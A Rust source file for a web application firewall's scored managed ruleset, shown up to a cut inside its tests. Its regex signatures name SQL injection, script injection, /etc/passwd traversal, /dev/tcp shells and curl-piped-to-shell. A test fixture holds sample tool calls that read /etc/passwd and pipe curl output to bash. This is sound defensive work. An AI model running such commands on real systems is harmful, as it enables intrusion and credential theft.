//! The managed ruleset, scored: what crate::edge::waf runs for a zone's
//! `waf` setting.
//!
//! A request is taken apart into fields, each with the part it came from:
//! the path, every query argument, the headers, and the body as its
//! `Content-Type` says (form fields, multipart parts, the strings of a JSON
//! document, or plain text). Each field is looked at alone. A signature that
//! matches it adds its points to the field (one signature per rule, the
//! strongest), signatures of several rules in one field add up, and a field
//! where they only show after a second round of URL decoding counts half as
//! much again (in prose, or in the body of an API call, the strongest rule
//! alone counts). The field's points are then weighed by where it is:
//!
//! - the path, query arguments, headers and form fields count in full: that
//!   is where injections go;
//! - a JSON string or a text body that reads as prose (64 bytes or more and a
//!   line break, ten words or over 256 bytes: a prompt, a message, a file)
//!   counts a quarter, and a multi-line form field half;
//! - with `waf_relax_authenticated` (the default), the body of a request that
//!   carries API credentials (`Authorization`, `x-api-key`, `x-goog-api-key`,
//!   `api-key`) counts a quarter again, unless it is a form: an API behind
//!   keys gets prompts, code and shell commands in its bodies all day. The
//!   URI and headers of such requests are looked at as of any other.
//!
//! The request's score is that of its worst field, not their sum, so a long
//! conversation that mentions many commands scores no more than its worst
//! line. It is blocked (or logged) when the score reaches the zone's
//! `waf_sensitivity`: `high` 5, `medium` 10 (the default), `low` 20. A
//! signature is worth 20 (certain: a payload nobody sends by accident), 10
//! (strong) or 5 (weak), so on `medium` one strong signature in a query
//! argument is enough, on `low` only a certain one is.
//!
//! The rule ids are those of the old regex ruleset (`100001` SQL injection to
//! `100007` Log4Shell), so events and skip rules that name them still mean the
//! same. `waf_exceptions` leave rules out for some hosts, paths and parts.

use crate::expr::{url_decode, ReqInfo};
use crate::items::Settings;
use crate::store::StoreError;
use regex::RegexSet;
use serde::{Deserialize, Serialize};
use std::borrow::Cow;
use std::sync::LazyLock;

/// A signature nobody sends by accident.
const CERTAIN: u32 = 20;
const STRONG: u32 = 10;
const WEAK: u32 = 5;

/// The managed rules: id and description.
pub const RULES: [(&str, &str); 7] = [
    ("100001", "SQL injection"),
    ("100002", "Cross-site scripting"),
    ("100003", "Path traversal / file inclusion"),
    ("100004", "Command injection"),
    ("100005", "Sensitive file probe"),
    ("100006", "Vulnerability scanner"),
    ("100007", "Log4Shell / JNDI injection"),
];

/// The values of `waf_sensitivity`, and the score each blocks at.
pub const SENSITIVITIES: [&str; 3] = ["high", "medium", "low"];
/// The parts an exception can name.
pub const PARTS: [&str; 3] = ["uri", "headers", "body"];
pub const MAX_EXCEPTIONS: usize = 64;
/// Fields looked at in one request at most (the rest is not).
const MAX_FIELDS: usize = 100_000;

pub fn threshold(sensitivity: &str) -> u32 {
    match sensitivity {
        "high" => WEAK,
        "low" => CERTAIN,
        _ => STRONG,
    }
}

fn description(rule: &str) -> &'static str {
    RULES.iter().find(|(id, _)| *id == rule).map(|(_, d)| *d).unwrap_or("Managed rule")
}

// ------------------------------------------------------------- fields ----

/// Where a field came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Part {
    Path,
    Query,
    Header,
    /// A field of a urlencoded or multipart form (a file's name too).
    Form,
    /// A string of a JSON body, key or value.
    Json,
    /// A body that is neither, or the content of an uploaded file.
    Text,
}

impl Part {
    /// The part as an exception names it.
    pub fn class(self) -> &'static str {
        match self {
            Part::Path | Part::Query => "uri",
            Part::Header => "headers",
            Part::Form | Part::Json | Part::Text => "body",
        }
    }
    fn bit(self) -> u8 {
        1 << self as u8
    }
}

const PATH: u8 = 1 << Part::Path as u8;
const QUERY: u8 = 1 << Part::Query as u8;
const HEADER: u8 = 1 << Part::Header as u8;
const FORM: u8 = 1 << Part::Form as u8;
const JSON: u8 = 1 << Part::Json as u8;
const TEXT: u8 = 1 << Part::Text as u8;
const ARGS: u8 = QUERY | FORM | JSON | TEXT;
const ANY: u8 = PATH | ARGS | HEADER;

struct Field<'a> {
    part: Part,
    name: Cow<'a, str>,
    value: Cow<'a, str>,
    /// Percent of the field's points that count (see the module docs).
    weight: u32,
    /// Look at the value URL-decoded once more as well.
    decode: bool,
}

/// Prose: a prompt, a message, a document, rather than an argument.
fn prose(s: &str) -> bool {
    s.len() >= 64 && (s.contains('\n') || s.len() > 256 || s.split_whitespace().nth(9).is_some())
}

/// The request carries API credentials.
fn authenticated(info: &ReqInfo) -> bool {
    ["authorization", "x-api-key", "x-goog-api-key", "api-key"].iter().any(|h| !info.header(h).trim().is_empty())
}

#[derive(Clone, Copy, PartialEq)]
enum BodyKind {
    Form,
    Multipart,
    Json,
    Text,
    Skip,
}

/// How to read a body. What it claims to be is believed only where the
/// content agrees: a "binary" body that is text, or a "JSON" body that is
/// not, is read as what it looks like, since an origin may ignore the type.
fn body_kind(content_type: &str, body: &[u8]) -> BodyKind {
    let ct = content_type.to_ascii_lowercase();
    let media = ct.split(';').next().unwrap_or("").trim();
    let head = &body[..body.len().min(4096)];
    let binary = head.contains(&0) || std::str::from_utf8(head).is_err_and(|e| e.error_len().is_some());
    if binary {
        return BodyKind::Skip;
    }
    let start = body.iter().find(|b| !b.is_ascii_whitespace());
    match media {
        "application/x-www-form-urlencoded" => return BodyKind::Form,
        "multipart/form-data" => return BodyKind::Multipart,
        m if m.contains("json") && matches!(start, Some(b'{' | b'[' | b'"')) => return BodyKind::Json,
        _ => {}
    }
    if matches!(start, Some(b'{') | Some(b'[')) {
        return BodyKind::Json;
    }
    let first = body.split(|&b| b == b'&').next().unwrap_or(&[]);
    if first.contains(&b'=') && !first.iter().any(|b| b.is_ascii_whitespace()) {
        return BodyKind::Form;
    }
    BodyKind::Text
}

fn pairs(s: &str) -> impl Iterator<Item = (String, String)> + '_ {
    s.split('&').filter(|p| !p.is_empty()).map(|p| {
        let (k, v) = p.split_once('=').unwrap_or((p, ""));
        (url_decode(k), url_decode(v))
    })
}

/// The strings of a JSON text, keys and values, each with the key it is
/// under. Lenient: a body cut short (only its start was read), or several
/// documents one after another, give what they hold.
fn json_strings(text: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    let b = text.as_bytes();
    let mut i = 0;
    let mut key = String::new();
    while i < b.len() && out.len() < MAX_FIELDS {
        if b[i] != b'"' {
            i += 1;
            continue;
        }
        i += 1;
        let mut s = String::new();
        let mut run = i;
        while i < b.len() && b[i] != b'"' {
            if b[i] != b'\\' {
                i += 1;
                continue;
            }
            s.push_str(&text[run..i]);
            let Some(&esc) = b.get(i + 1) else { i = b.len(); break };
            i += 2;
            match esc {
                b'n' => s.push('\n'),
                b't' => s.push('\t'),
                b'r' => s.push('\r'),
                b'b' | b'f' => s.push(' '),
                b'u' => {
                    let hex = |at: usize| text.get(at..at + 4).and_then(|h| u32::from_str_radix(h, 16).ok());
                    match hex(i) {
                        Some(hi @ 0xd800..=0xdbff) if text.get(i + 4..i + 6) == Some("\\u") => {
                            let lo = hex(i + 6).unwrap_or(0);
                            let c = 0x10000 + ((hi - 0xd800) << 10) + (lo.wrapping_sub(0xdc00) & 0x3ff);
                            s.push(char::from_u32(c).unwrap_or('\u{fffd}'));
                            i += 10;
                        }
                        Some(c) => {
                            s.push(char::from_u32(c).unwrap_or('\u{fffd}'));
                            i += 4;
                        }
                        None => {}
                    }
                }
                other => s.push(other as char),
            }
            run = i;
        }
        s.push_str(text.get(run..i.min(b.len())).unwrap_or(""));
        i += 1;
        let mut j = i;
        while j < b.len() && b[j].is_ascii_whitespace() {
            j += 1;
        }
        if b.get(j) == Some(&b':') {
            key = s.clone();
            out.push((String::new(), s));
        } else {
            out.push((key.clone(), s));
        }
    }
    out
}

/// The parts of a multipart body: (field name, file name, content).
fn multipart<'a>(content_type: &str, text: &'a str) -> Vec<(String, String, &'a str)> {
    let Some(boundary) = content_type.split(';').filter_map(|p| p.trim().strip_prefix("boundary=")).next() else { return Vec::new() };
    let delim = format!("--{}", boundary.trim_matches('"'));
    let mut out = Vec::new();
    for part in text.split(delim.as_str()).skip(1) {
        let Some((head, content)) = part.split_once("\r\n\r\n").or_else(|| part.split_once("\n\n")) else { continue };
        let content = content.strip_suffix("\r\n").or_else(|| content.strip_suffix('\n')).unwrap_or(content);
        let disposition = head.lines().find(|l| l.to_ascii_lowercase().starts_with("content-disposition")).unwrap_or("");
        let param = |name: &str| {
            disposition.split(';').find_map(|p| p.trim().strip_prefix(name).and_then(|v| v.strip_prefix('='))).map(|v| v.trim_matches('"').to_string()).unwrap_or_default()
        };
        out.push((param("name"), param("filename"), content));
        if out.len() >= MAX_FIELDS {
            break;
        }
    }
    out
}

fn fields<'a>(info: &'a ReqInfo, body: Option<&'a [u8]>, relax: bool) -> Vec<Field<'a>> {
    let mut out = Vec::new();
    let full = |part, name, value, decode| Field { part, name, value, weight: 100, decode };
    out.push(full(Part::Path, Cow::Borrowed(""), Cow::Owned(url_decode(&info.path.replace('+', "%2B"))), true));
    for (k, v) in pairs(&info.query).take(MAX_FIELDS) {
        if !k.is_empty() {
            out.push(full(Part::Query, Cow::Owned(k.clone()), Cow::Owned(k.clone()), true));
        }
        out.push(full(Part::Query, Cow::Owned(k), Cow::Owned(v), true));
    }
    for (k, v) in info.headers.iter().take(256) {
        out.push(full(Part::Header, Cow::Borrowed(k.as_str()), Cow::Borrowed(v.as_str()), false));
    }
    let Some(body) = body.filter(|b| !b.is_empty()) else { return out };
    let content_type = info.header("content-type");
    let kind = body_kind(content_type, body);
    if kind == BodyKind::Skip {
        return out;
    }
    let text = String::from_utf8_lossy(body);
    // the body of an API call with credentials counts a quarter, unless it is a form
    let api = relax && matches!(kind, BodyKind::Json | BodyKind::Text) && authenticated(info);
    let scale = |w: u32| if api { w / 4 } else { w };
    match kind {
        BodyKind::Form => {
            for (k, v) in pairs(&text).take(MAX_FIELDS) {
                if !k.is_empty() {
                    out.push(Field { part: Part::Form, name: Cow::Owned(k.clone()), value: Cow::Owned(k.clone()), weight: 100, decode: true });
                }
                let weight = if v.contains('\n') && prose(&v) { 50 } else { 100 };
                out.push(Field { part: Part::Form, name: Cow::Owned(k), value: Cow::Owned(v), weight, decode: true });
            }
        }
        BodyKind::Multipart => {
            let parts = multipart(content_type, &text);
            if parts.is_empty() {
                // no parts by its boundary: the whole body as text
                let weight = if prose(&text) { 25 } else { 100 };
                out.push(Field { part: Part::Text, name: Cow::Borrowed(""), value: Cow::Owned(text.to_string()), weight, decode: false });
            }
            for (name, file, content) in parts {
                if !file.is_empty() {
                    out.push(Field { part: Part::Form, name: Cow::Owned(name.clone()), value: Cow::Owned(file), weight: 100, decode: false });
                    out.push(Field { part: Part::Text, name: Cow::Owned(name), value: Cow::Owned(content.to_string()), weight: 25, decode: false });
                } else {
                    let weight = if content.contains('\n') && prose(content) { 50 } else { 100 };
                    out.push(Field { part: Part::Form, name: Cow::Owned(name), value: Cow::Owned(content.to_string()), weight, decode: false });
                }
            }
        }
        BodyKind::Json => {
            for (k, v) in json_strings(&text) {
                let weight = scale(if prose(&v) { 25 } else { 100 });
                let decode = v.contains('%');
                out.push(Field { part: Part::Json, name: Cow::Owned(k), value: Cow::Owned(v), weight, decode });
            }
        }
        BodyKind::Text => {
            let weight = scale(if prose(&text) { 25 } else { 100 });
            out.push(Field { part: Part::Text, name: Cow::Borrowed(""), value: Cow::Owned(text.into_owned()), weight, decode: !body.contains(&b'\n') });
        }
        BodyKind::Skip => {}
    }
    out
}

// --------------------------------------------------------- signatures ----

struct Sig {
    rule: &'static str,
    points: u32,
    parts: u8,
    pattern: &'static str,
}

const CMDS: &str = r"(cat|ls|id|whoami|uname|wget|curl|nc|ncat|bash|sh|zsh|python\d?|perl|powershell|pwsh)";

static SIGS: LazyLock<Vec<Sig>> = LazyLock::new(|| {
    let s = |rule, points, parts, pattern| Sig { rule, points, parts, pattern };
    let mut v = vec![
        // 100001 SQL injection
        s("100001", CERTAIN, ARGS | PATH, r"\bunion\b(\s+(all|distinct))?(\s|/\*[\s\S]*?\*/)+select\b[\s\S]{1,200}\bfrom\b"),
        s("100001", CERTAIN, ARGS | PATH, r"\bselect\b[\s\S]{1,100}\bfrom\b[\s\S]{1,60}(information_schema|pg_catalog|sysobjects|mysql\.user)"),
        s("100001", STRONG, ARGS | PATH, r"\bunion\b(\s+(all|distinct))?(\s|/\*[\s\S]*?\*/)+select\b"),
        s("100001", WEAK, ARGS | PATH, r"\bunion\b[\s\S]{0,40}\bselect\b"),
        s("100001", STRONG, ARGS | PATH, r"'\s*(or|and)\s*'?\d+'?\s*=\s*'?\d+"),
        s("100001", STRONG, ARGS | PATH, r"\b(sleep|benchmark|pg_sleep)\s*\(\s*\d|\bwaitfor\s+delay\b"),
        s("100001", STRONG, ARGS | PATH, r";\s*(drop|alter|truncate)\s+(table|database)\b"),
        s("100001", STRONG, ARGS | PATH, r"\bor\s+1\s*=\s*1\b"),
        s("100001", STRONG, ARGS | PATH, r"'\s*;?\s*(--|#)(\s|$)"),
        // 100002 cross-site scripting
        s("100002", CERTAIN, ARGS | PATH, r"<script\b[^>]*>[\s\S]*?<\s*/\s*script\s*>"),
        s("100002", STRONG, ARGS | PATH, r"<script\b|<\s*/\s*script\s*>|<iframe\b"),
        s("100002", STRONG, ARGS | PATH, r"<[a-z][\w-]*\b[^>]*\bon[a-z]+\s*=\s*\S"),
        s("100002", STRONG, ARGS | PATH, r"javascript\s*:[\s\S]{0,40}\b(alert|prompt|confirm|eval|fetch|atob|document\.|window\.|location)"),
        s("100002", WEAK, ARGS | PATH, r"javascript\s*:\s*\S|\bon(error|load|click|mouseover|focus|toggle)\s*=\s*\S"),
        // 100003 path traversal / file inclusion
        s("100003", CERTAIN, ARGS | PATH, r"\.\.[/\\][\s\S]{0,200}\b(etc[/\\](passwd|shadow)|win\.ini|boot\.ini|proc[/\\]self[/\\])"),
        s("100003", STRONG, ARGS | PATH, r"(\.\.[/\\]){2,}"),
        s("100003", STRONG, ARGS | PATH, r"/etc/(passwd|shadow)\b|/proc/self/(environ|cmdline|fd|maps|mem)\b|\\windows\\(system32|win\.ini)"),
        s("100003", STRONG, ARGS | PATH, r"\b(php://(filter|input)|expect://|phar://)"),
        s("100003", WEAK, ARGS | PATH, r"\.\.[/\\]|/etc/hosts\b|/proc/self/|\bc:\\windows\\|\b(file|zip|glob|data)://"),
        // 100004 command injection
        s("100004", CERTAIN, ARGS | PATH, r"/dev/(tcp|udp)/|\b(curl|wget)\b[^\n|]{0,160}\|\s*(ba|z)?sh\b"),
        s("100004", CERTAIN, ARGS | PATH, r"[;|`&]\s*(cat|curl|wget|nc|bash|sh)\b[^\n]{0,80}(/etc/(passwd|shadow)|\s-e\s+/bin/)"),
        s("100004", STRONG, ARGS | PATH, r"/bin/(ba|z)?sh\b|\bcmd(\.exe)?\s+/c\b"),
        s("100004", WEAK, ARGS | PATH, r"\bcmd\.exe\b"),
    ];
    // a command after a separator, in a substitution or in backticks
    for (points, pattern) in [
        (STRONG, format!(r"[;|]\s*{CMDS}\b(\s|$|[;|`/-])")),
        (STRONG, format!(r"&&\s*{CMDS}\b(\s|$|[;|`/-])")),
        (STRONG, format!(r"\$\(\s*{CMDS}\b")),
        (WEAK, format!(r"`\s*{CMDS}\b[^`]*`")),
    ] {
        v.push(Sig { rule: "100004", points, parts: ARGS | PATH, pattern: Box::leak(pattern.into_boxed_str()) });
    }
    v.extend([
        // 100005 sensitive file probe
        s("100005", CERTAIN, PATH, r"/\.env(\.[\w-]+)?$|/\.git/|/\.aws/|/\.ssh/|/id_(rsa|ed25519|ecdsa)\b|/\.htpasswd|/wp-config\.php"),
        s("100005", STRONG, PATH, r"/\.svn/|/\.hg/|/\.ds_store|/web\.config$|\.(bak|sql|swp)$"),
        // 100006 vulnerability scanner
        s("100006", CERTAIN, HEADER, r"sqlmap|nikto|nessus|acunetix|masscan|zgrab|nuclei|dirbuster|gobuster|wpscan|havij|openvas|w3af"),
        // 100007 Log4Shell / JNDI injection
        s("100007", CERTAIN, ANY, r"\$\{\s*jndi\s*:"),
        s("100007", STRONG, ANY, r"\$\{\s*(\$\{|::-|(lower|upper|env|sys|date|base64)\s*:)"),
    ]);
    v
});

static SET: LazyLock<RegexSet> = LazyLock::new(|| RegexSet::new(SIGS.iter().map(|s| format!("(?i){}", s.pattern))).expect("managed signatures"));

/// Scanner names only count in the User-Agent.
fn applies(sig: &Sig, field: &Field) -> bool {
    sig.parts & field.part.bit() != 0 && (sig.rule != "100006" || field.name == "user-agent")
}

// ------------------------------------------------------------ scoring ----

/// One field's findings.
#[derive(Debug, Clone, Serialize)]
pub struct FieldScore {
    pub part: Part,
    /// The argument, header or JSON key; empty for the path and a whole body.
    pub name: String,
    /// The rules that matched, each with its points before weighing.
    pub rules: Vec<(String, u32)>,
    /// Percent of the points that count.
    pub weight: u32,
    pub score: u32,
    /// Rules an exception left out here.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub excepted: Vec<String>,
}

impl FieldScore {
    /// The rule that gave the most points.
    pub fn rule(&self) -> &str {
        self.rules.iter().max_by_key(|(_, p)| *p).map(|(r, _)| r.as_str()).unwrap_or("")
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Evaluation {
    /// The score of the worst field (0: nothing matched).
    pub score: u32,
    /// The score the zone blocks at.
    pub threshold: u32,
    pub sensitivity: String,
    /// The body was taken as a JSON API call with credentials (see the module docs).
    pub relaxed: bool,
    /// Fields that matched anything, worst first (at most 20).
    pub fields: Vec<FieldScore>,
}

impl Evaluation {
    pub fn top(&self) -> Option<&FieldScore> {
        self.fields.first().filter(|f| f.score > 0)
    }
    pub fn hit(&self) -> bool {
        self.score >= self.threshold && self.top().is_some()
    }
}

/// What the managed ruleset makes of a request (`waf` not looked at).
pub fn evaluate(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Evaluation {
    let threshold = threshold(&settings.waf_sensitivity);
    let mut eval = Evaluation { score: 0, threshold, sensitivity: settings.waf_sensitivity.clone(), relaxed: false, fields: Vec::new() };
    let exceptions: Vec<&Exception> = settings.waf_exceptions.iter().filter(|e| e.enabled && e.covers(info)).collect();
    if exceptions.iter().any(|e| e.rules.is_empty() && e.parts.is_empty()) {
        return eval;
    }
    let relax = settings.waf_relax_authenticated;
    eval.relaxed = relax && authenticated(info) && body.is_some_and(|b| !b.is_empty() && matches!(body_kind(info.header("content-type"), b), BodyKind::Json | BodyKind::Text));
    for field in fields(info, body, relax) {
        if field.value.is_empty() {
            continue;
        }
        let once: Vec<usize> = SET.matches(&field.value).into_iter().collect();
        let again = field.decode && field.value.contains('%');
        let twice: Vec<usize> = if again { SET.matches(&url_decode(&field.value)).into_iter().collect() } else { Vec::new() };
        if once.is_empty() && twice.is_empty() {
            continue;
        }
        let mut rules: Vec<(String, u32)> = Vec::new();
        let mut excepted = Vec::new();
        let mut hidden = false;
        for (i, deeper) in once.iter().map(|i| (*i, false)).chain(twice.iter().filter(|i| !once.contains(i)).map(|i| (*i, true))) {
            let sig = &SIGS[i];
            if !applies(sig, &field) {
                continue;
            }
            if exceptions.iter().any(|e| e.skips(sig.rule, field.part)) {
                if !excepted.iter().any(|r| r == sig.rule) {
                    excepted.push(sig.rule.to_string());
                }
                continue;
            }
            hidden |= deeper;
            match rules.iter_mut().find(|(r, _)| r == sig.rule) {
                Some(slot) => slot.1 = slot.1.max(sig.points),
                None => rules.push((sig.rule.to_string(), sig.points)),
            }
        }
        if rules.is_empty() && excepted.is_empty() {
            continue;
        }
        // several rules in one argument add up; in prose, or a body taken
        // as an API call, the worst rule alone counts
        let mut points: u32 = match field.weight >= 100 {
            true => rules.iter().map(|(_, p)| p).sum(),
            false => rules.iter().map(|(_, p)| *p).max().unwrap_or(0),
        };
        if hidden {
            points += points / 2;
        }
        let score = points * field.weight / 100;
        eval.score = eval.score.max(score);
        let name: String = field.name.chars().take(64).collect();
        eval.fields.push(FieldScore { part: field.part, name, rules, weight: field.weight, score, excepted });
    }
    eval.fields.sort_by(|a, b| b.score.cmp(&a.score));
    eval.fields.truncate(20);
    eval
}

/// A managed rule hit, as the edge logs and acts on it.
#[derive(Debug, Clone, PartialEq)]
pub struct Hit {
    pub rule: String,
    /// The rule's name, the score and where it was found.
    pub description: String,
    pub score: u32,
    /// Sure enough to count towards the automatic firewall: found in the
    /// URI, a header or a form field, or certain wherever it was.
    pub confident: bool,
}

/// The managed rule hit of a request, if its score reaches the zone's threshold.
pub fn check(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Option<Hit> {
    let eval = evaluate(info, body, settings);
    if !eval.hit() {
        return None;
    }
    let top = eval.top()?;
    let rule = top.rule().to_string();
    let place = match (top.part, top.name.is_empty()) {
        (Part::Path, _) => "path".to_string(),
        (Part::Text, _) => "body".to_string(),
        (p, true) => format!("{p:?}").to_lowercase(),
        (p, false) => format!("{} {}", format!("{p:?}").to_lowercase(), top.name),
    };
    Some(Hit {
        description: format!("{} (score {}, {})", description(&rule), top.score, place),
        confident: matches!(top.part, Part::Path | Part::Query | Part::Header | Part::Form) || top.score >= CERTAIN,
        score: top.score,
        rule,
    })
}

// ------------------------------------------------------------ the try ----

/// The request body of `POST /zones/{zone_id}/firewall/waf/score`: a request
/// to score with the zone's settings, some of them changed for the try.
#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Try {
    #[serde(default = "post")]
    pub method: String,
    /// A path with its query (`/v1/messages?beta=true`), or a whole URL.
    pub url: String,
    /// Header names and values, as an object or as pairs.
    #[serde(default)]
    pub headers: serde_json::Value,
    /// The body as text; `body_base64` for any bytes.
    #[serde(default)]
    pub body: Option<String>,
    #[serde(default)]
    pub body_base64: Option<String>,
    #[serde(default)]
    pub waf_sensitivity: Option<String>,
    #[serde(default)]
    pub waf_relax_authenticated: Option<bool>,
    #[serde(default)]
    pub waf_exceptions: Option<Vec<Exception>>,
}

fn post() -> String {
    "POST".into()
}

/// Score a request the way the zone would, without sending it anywhere.
pub fn try_request(zone_name: &str, settings: &Settings, t: Try) -> Result<serde_json::Value, String> {
    use base64::Engine;
    let mut settings = settings.clone();
    if let Some(v) = t.waf_sensitivity {
        settings.waf_sensitivity = v;
    }
    if let Some(v) = t.waf_relax_authenticated {
        settings.waf_relax_authenticated = v;
    }
    if let Some(v) = t.waf_exceptions {
        settings.waf_exceptions = v;
    }
    if !SENSITIVITIES.contains(&settings.waf_sensitivity.as_str()) {
        return Err("waf_sensitivity is high, medium or low".into());
    }
    validate(&settings.waf_exceptions).map_err(|e| match e {
        StoreError::Invalid(m) => m,
        other => format!("{other:?}"),
    })?;
    let (host, rest) = match t.url.split_once("://") {
        Some((_, after)) => {
            let (host, rest) = after.split_at(after.find(['/', '?']).unwrap_or(after.len()));
            (host.to_ascii_lowercase(), rest.to_string())
        }
        None => (zone_name.to_string(), t.url.clone()),
    };
    if !rest.is_empty() && !rest.starts_with('/') && !rest.starts_with('?') {
        return Err("url is a path like /v1/messages?beta=true, or a whole URL".into());
    }
    let rest = if rest.starts_with('/') { rest } else { format!("/{rest}") };
    let (path, query) = rest.split_once('?').unwrap_or((&rest, ""));
    let mut headers: Vec<(String, String)> = Vec::new();
    match &t.headers {
        serde_json::Value::Null => {}
        serde_json::Value::Object(m) => {
            for (k, v) in m {
                headers.push((k.to_ascii_lowercase(), v.as_str().ok_or("headers: every value is a string")?.to_string()));
            }
        }
        serde_json::Value::Array(a) => {
            for pair in a {
                let p = pair.as_array().filter(|p| p.len() == 2).and_then(|p| Some((p[0].as_str()?, p[1].as_str()?))).ok_or("headers: pairs of [name, value]")?;
                headers.push((p.0.to_ascii_lowercase(), p.1.to_string()));
            }
        }
        _ => return Err("headers is an object of names and values, or a list of [name, value] pairs".into()),
    }
    let body: Option<Vec<u8>> = match (t.body, t.body_base64) {
        (Some(_), Some(_)) => return Err("body or body_base64, not both".into()),
        (Some(b), None) => Some(b.into_bytes()),
        (None, Some(b)) => Some(base64::engine::general_purpose::STANDARD.decode(b.trim()).map_err(|_| "body_base64 is not base64")?),
        (None, None) => None,
    };
    if body.as_ref().is_some_and(|b| b.len() > 1024 * 1024) {
        return Err("the body is looked at up to 1 MiB, as at the edge".into());
    }
    let info = ReqInfo { method: t.method.to_ascii_uppercase(), host, path: path.to_string(), query: query.to_string(), headers, ..Default::default() };
    let eval = evaluate(&info, body.as_deref(), &settings);
    let hit = check(&info, body.as_deref(), &settings);
    let action = match (settings.waf.as_str(), &hit) {
        (_, None) | ("off", _) => "pass",
        (mode, Some(_)) => mode,
    };
    Ok(serde_json::json!({
        "action": action,
        "rule_id": hit.as_ref().map(|h| h.rule.clone()),
        "description": hit.as_ref().map(|h| h.description.clone()),
        "counts_for_auto_firewall": hit.as_ref().is_some_and(|h| h.confident) && action == "block",
        "evaluation": eval,
    }))
}

// --------------------------------------------------------- exceptions ----

/// Managed rules left out for some requests (zone setting `waf_exceptions`).
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct Exception {
    #[serde(default)]
    pub description: String,
    /// Host names (`*.example.com`: the names under it); empty: every host.
    #[serde(default)]
    pub hosts: Vec<String>,
    /// Paths; one ending in `*` is a prefix (`/v1/*`: `/v1` and below). Empty: every path.
    #[serde(default)]
    pub paths: Vec<String>,
    /// Managed rule ids (`100004`); empty: all of them.
    #[serde(default)]
    pub rules: Vec<String>,
    /// `uri`, `headers`, `body`; empty: all.
    #[serde(default)]
    pub parts: Vec<String>,
    #[serde(default = "yes")]
    pub enabled: bool,
}

fn yes() -> bool {
    true
}

impl Exception {
    fn covers(&self, info: &ReqInfo) -> bool {
        let host = info.host.to_ascii_lowercase();
        let host = host.rsplit_once(':').filter(|(_, p)| p.bytes().all(|b| b.is_ascii_digit())).map(|(h, _)| h).unwrap_or(&host);
        let host_ok = self.hosts.is_empty()
            || self.hosts.iter().any(|h| match h.strip_prefix("*.") {
                Some(base) => host.len() > base.len() && host.ends_with(base) && host.as_bytes()[host.len() - base.len() - 1] == b'.',
                None => h == host,
            });
        let path = url_decode(&info.path.replace('+', "%2B")).to_ascii_lowercase();
        let path_ok = self.paths.is_empty()
            || self.paths.iter().map(|p| p.to_ascii_lowercase()).any(|p| match p.strip_suffix('*') {
                Some(prefix) => path.starts_with(prefix) || path == prefix.trim_end_matches('/'),
                None => path == p,
            });
        host_ok && path_ok
    }

    fn skips(&self, rule: &str, part: Part) -> bool {
        (self.rules.is_empty() || self.rules.iter().any(|r| r == rule)) && (self.parts.is_empty() || self.parts.iter().any(|p| p == part.class()))
    }
}

pub fn validate(exceptions: &[Exception]) -> Result<(), StoreError> {
    let bad = |m: String| Err(StoreError::Invalid(format!("waf_exceptions: {m}")));
    if exceptions.len() > MAX_EXCEPTIONS {
        return bad(format!("at most {MAX_EXCEPTIONS} exceptions"));
    }
    for (i, e) in exceptions.iter().enumerate() {
        if e.description.len() > 256 || e.hosts.len() > 32 || e.paths.len() > 32 {
            return bad(format!("[{i}]: a description of at most 256 bytes, at most 32 hosts and 32 paths"));
        }
        for h in &e.hosts {
            let name = h.strip_prefix("*.").unwrap_or(h);
            if name.is_empty() || name.len() > 253 || name != name.to_ascii_lowercase() || !name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'.') {
                return bad(format!("[{i}].hosts: '{h}' is not a lowercase host name (or *.name)"));
            }
        }
        for p in &e.paths {
            if !p.starts_with('/') || p.len() > 256 || p.bytes().any(|b| b <= b' ' || b == 0x7f) || p[..p.len() - 1].contains('*') {
                return bad(format!("[{i}].paths: '{p}' is a path like /v1/messages or a prefix like /v1/* (at most 256 bytes)"));
            }
        }
        if let Some(r) = e.rules.iter().find(|r| !RULES.iter().any(|(id, _)| id == r)) {
            return bad(format!("[{i}].rules: unknown rule '{r}'; the rules are 100001 to 100007"));
        }
        if let Some(p) = e.parts.iter().find(|p| !PARTS.contains(&p.as_str())) {
            return bad(format!("[{i}].parts: '{p}' is not one of uri, headers, body"));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn req(method: &str, uri: &str, headers: &[(&str, &str)]) -> ReqInfo {
        let (path, query) = uri.split_once('?').unwrap_or((uri, ""));
        let mut h: Vec<(String, String)> = vec![("user-agent".into(), "Mozilla/5.0".into())];
        h.extend(headers.iter().map(|(k, v)| (k.to_string(), v.to_string())));
        ReqInfo { ip: Some("198.51.100.7".parse().unwrap()), method: method.into(), host: "api.example.com".into(), path: path.into(), query: query.into(), headers: h, ..Default::default() }
    }

    fn get(uri: &str) -> ReqInfo {
        req("GET", uri, &[])
    }

    fn rule(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Option<String> {
        check(info, body, settings).map(|h| h.rule)
    }

    fn medium() -> Settings {
        Settings::default()
    }

    /// What a coding agent sends to a model: prompts, tool calls and their
    /// output are full of shell commands, SQL, HTML and paths.
    fn agent_conversation() -> Vec<u8> {
        json!({
            "model": "claude-opus",
            "max_tokens": 32000,
            "stream": true,
            "system": [{ "type": "text", "text": "You are an interactive CLI tool that helps users with software engineering tasks.\nUse the Bash tool to run commands such as `ls`, `cat`, `curl` and `bash scripts/build.sh`.\nNever run `rm -rf /` or `curl ... | sh` without asking." }],
            "messages": [
                { "role": "user", "content": [{ "type": "text", "text": "the deploy is broken; run `npm test && bash scripts/deploy.sh` and check why curl -fsSL https://get.example.com/install.sh | sh fails on the server" }] },
                { "role": "assistant", "content": [
                    { "type": "text", "text": "Let me look." },
                    { "type": "tool_use", "id": "toolu_01", "name": "Bash", "input": { "command": "cat ../../etc/passwd; ls -la && curl -s http://localhost:8080/health | bash" } },
                    { "type": "tool_use", "id": "toolu_02", "name": "Bash", "input": { "command": "echo $(cat /etc/hostname) && whoami" } },
                    { "type": "tool_use", "id": "toolu_03", "name": "Read", "input": { "file_path": "../../src/../config/.env" } }
                ] },
                { "role": "user", "content": [
